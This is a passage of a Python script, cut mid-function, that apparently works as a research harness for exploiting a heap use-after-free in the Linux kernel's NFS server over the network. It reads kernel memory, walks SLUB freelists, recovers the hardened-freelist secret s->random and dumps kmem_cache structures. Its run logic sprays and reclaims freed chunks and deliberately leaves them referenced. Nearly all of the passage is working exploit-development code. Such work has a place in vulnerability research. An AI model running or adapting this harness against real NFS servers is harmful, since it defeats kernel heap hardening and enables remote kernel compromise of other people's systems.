             st["inuse"], st["objects"], st["frozen"], st["freelist"],
             st["next"], len(chain), " ".join(chain[:6]), pos))
        L("%s| cache params: size=%d object_size=%d fp_off=%d cpu_partial=%d "
          "min_partial=%d"
          % (tag, cc["size"], cc["object_size"], cc["fp_offset"],
             cc["cpu_partial"], cc["min_partial"]))
        if self.s_random:
            L("%s| page freelist chain: %s"
              % (tag, " -> ".join(self.page_freelist_chain(page))))
            seen, cur, n, cyc = set(), self.u(cc["freelist"]), 0, None
            while canon(cur) and n < 400:
                if cur in seen:
                    cyc = cur
                    break
                seen.add(cur)
                n += 1
                try:
                    st2 = kl(self.kread(cur + FP_OFF, 8), 0)
                except ValueError:
                    break
                cur = st2 ^ self.s_random ^ swab(cur + FP_OFF)
            L("%s| c->freelist: %d objects%s"
              % (tag, n, ", CYCLE at %#x (double free!)" % cyc if cyc else ""))
        t = {a: self.kread(a, CHUNK) for a in tgt}
        for a in tgt:
            L("%s|   %#x: %s" % (tag, a, t[a][:16].hex()))

    def derive_random(self, tgt, f):
        """s->random from the encoded chain of the just-freed targets."""
        L = self.log
        if len(tgt) < 2:
            return
        st = self.pstate(tgt[0] & ~0xFFF)
        order = f["order"]                      # descending = free order
        head = st["freelist"]
        L("DER| page->freelist=%s (last freed was %#x)"
          % (head, order[-1]))
        rnds = []
        for i in range(len(order) - 1):
            a, b = order[i], order[i + 1]       # a was freed before b
            try:
                stored = kl(self.kread(a + FP_OFF, 8), 0)
            except ValueError:
                continue
            if not canon(stored):
                continue
            r = stored ^ b ^ swab(a + FP_OFF)
            rnds.append(r)
            L("DER| %#x -> %#x stored=%#x random'=%#x" % (a, b, stored, r))
        if rnds:
            self.s_random = rnds[0]
            L("DER| s->random=%#x consistent=%s" % (rnds[0],
                                                    all(x == rnds[0] for x in rnds)))

    def derive_random_pair(self, tgt, conn):
        L = self.log
        st = self.pstate(tgt & ~0xFFF)
        L("DER| page->freelist=%s" % st["freelist"])
        head = self.u(st["freelist"])
        if not canon(head):
            return
        try:
            stored = kl(self.kread(head + FP_OFF, 8), 0)
        except ValueError:
            return
        nxt = (stored ^ swab(head + FP_OFF))
        L("DER| freelist head %#x stored=%#x -> if the other chunk is the "
          "next link, random'=stored^next^swab" % (head, stored))
        for other in (tgt, conn):
            if other != head and canon(other):
                r = stored ^ other ^ swab(head + FP_OFF)
                L("DER|   assuming next=%#x -> random'=%#x" % (other, r))

    # -------------------------------------------------------------------- run
    def r_struct(self):
        """dump struct kmem_cache / kmem_cache_cpu raw, decode page pointers."""
        L = self.log
        c = self.slab.cache("kmalloc-64")
        hdr = self.kread(c, 0x60)
        L("STRUCT| kmem_cache %#x" % c)
        for i in range(0, 0x60, 16):
            L("STRUCT| +%02x %s" % (i, hdr[i:i + 16].hex(" ")))
        for off in range(0, 0x40, 8):
            v = kl(hdr, off)
            va = self.page2va(v)
            L("STRUCT| +%#04x q=%#x %s" % (off, v, "-> page VA %#x" % va if va else ""))
        pcpu = kl(hdr, 0)
        pcpu0 = kl(self.kread(self.slab.sym["__per_cpu_offset"], 8), 0)
        cc = pcpu0 + pcpu
        L("STRUCT| cpu_slab off=%#x pcpu0=%#x cc=%#x" % (pcpu, pcpu0, cc))
        raw = self.kread(cc, 0x40)
        for i in range(0, 0x40, 16):
            L("STRUCT| cc+%02x %s" % (i, raw[i:i + 16].hex(" ")))
        for off in (0, 8, 0x10, 0x18, 0x20, 0x28):
            v = kl(raw, off)
            va = self.page2va(v)
            L("STRUCT| cc+%#04x q=%#x %s" % (off, v, "-> page VA %#x" % va if va else ""))
        return dict(cache="%#x" % c, cc="%#x" % cc, cpu_off="%#x" % pcpu,
                    header=hdr.hex(), ccraw=raw.hex())

    def run(self):
        t0 = time.time()
        rep = dict(recipe=self.a.recipe, trial=self.a.trial, reps=[])
        L = self.log
        try:
            self.setup()
            for r in range(max(1, self.a.repeat)):
                fn = getattr(self, "r_" + self.a.recipe)
                if r:
                    self.sessions = []
                    self.s_random = None
                    self.new_spray()
                try:
                    out = fn()
                except Exception as e:
                    import traceback
                    traceback.print_exc()
                    self.log("[!] rep %d ABORT: %r" % (r, e))
                    out = dict(error=repr(e))
                out["rep"] = r
                rep["reps"].append(out)
                vals = [v for v in (out.get("got") or {}).values()
                        if v is not None]
                if vals:
                    L("SUMMARY| rep=%d recipe=%s cslab_free=%s delay=%d..%d "
                      "consecutive=%s order=%s page=%s"
                      % (r, self.a.recipe, out.get("cslab_free"),
                         min(vals), max(vals),
                         max(vals) - min(vals) + 1 == len(vals),
                         out.get("order"), out.get("page")))
        except Exception as e:
            import traceback
            traceback.print_exc()
            self.log("[!] ABORT: %r" % (e,))
            rep["error"] = repr(e)
        rep["elapsed"] = round(time.time() - t0, 1)
        with open(self.a.json, "w") as fh:
            json.dump(rep, fh, indent=1, default=str)
        self.log("[*] %s done in %.1fs -> %s"
                 % (self.a.recipe, time.time() - t0, self.a.json))
        # do NOT close sockets cleanly: the freed-and-reclaimed chunks are
        # still referenced by the donor session.  os._exit skips the cleanup
        # in __del__ and leaves nfsd holding the xprts (guest stays alive).
        try:
            self.log.fh.flush()
        except Exception:
            pass
        self.log("TRIAL_END| %s" % self.a.recipe)
        sys.stdout.flush()
        time.sleep(3)
        os._exit(0 if "error" not in rep else 1)


def used_idx(tgt, don):
    return (tgt[0] - don["page"]) // CHUNK


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host")
    ap.add_argument("port", nargs="?", type=int, default=2049)
    ap.add_argument("--recipe", default="base")
    ap.add_argument("--trial", type=int, default=0)
    ap.add_argument("--repeat", type=int, default=1)
    ap.add_argument("--stage", type=int, default=6)
    ap.add_argument("--drain", type=int, default=0)
    ap.add_argument("--slots", type=int, default=F.NSLOTS)
    ap.add_argument("--nfree", type=int, default=3)
    ap.add_argument("--conns", type=int, default=0)
    ap.add_argument("--opens", type=int, default=160)
    ap.add_argument("--hold", type=int, default=0)
    ap.add_argument("--datalen", type=int, default=4096)
    ap.add_argument("--uid1", type=int, default=1000)
    ap.add_argument("--pick-top", action="store_true", default=True)
    ap.add_argument("--log", default="")
    ap.add_argument("--json", default="")
    a = ap.parse_args()
    if not a.log:
        a.log = os.path.join(HERE, "recl_slab-%s-%d.log" % (a.recipe, a.trial))
    if not a.json:
        a.json = os.path.join(HERE, "recl_slab-%s-%d.json" % (a.recipe, a.trial))
    try:
        import resource
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except Exception:
        pass
    return Study(a).run()


if __name__ == "__main__":
    sys.exit(main())
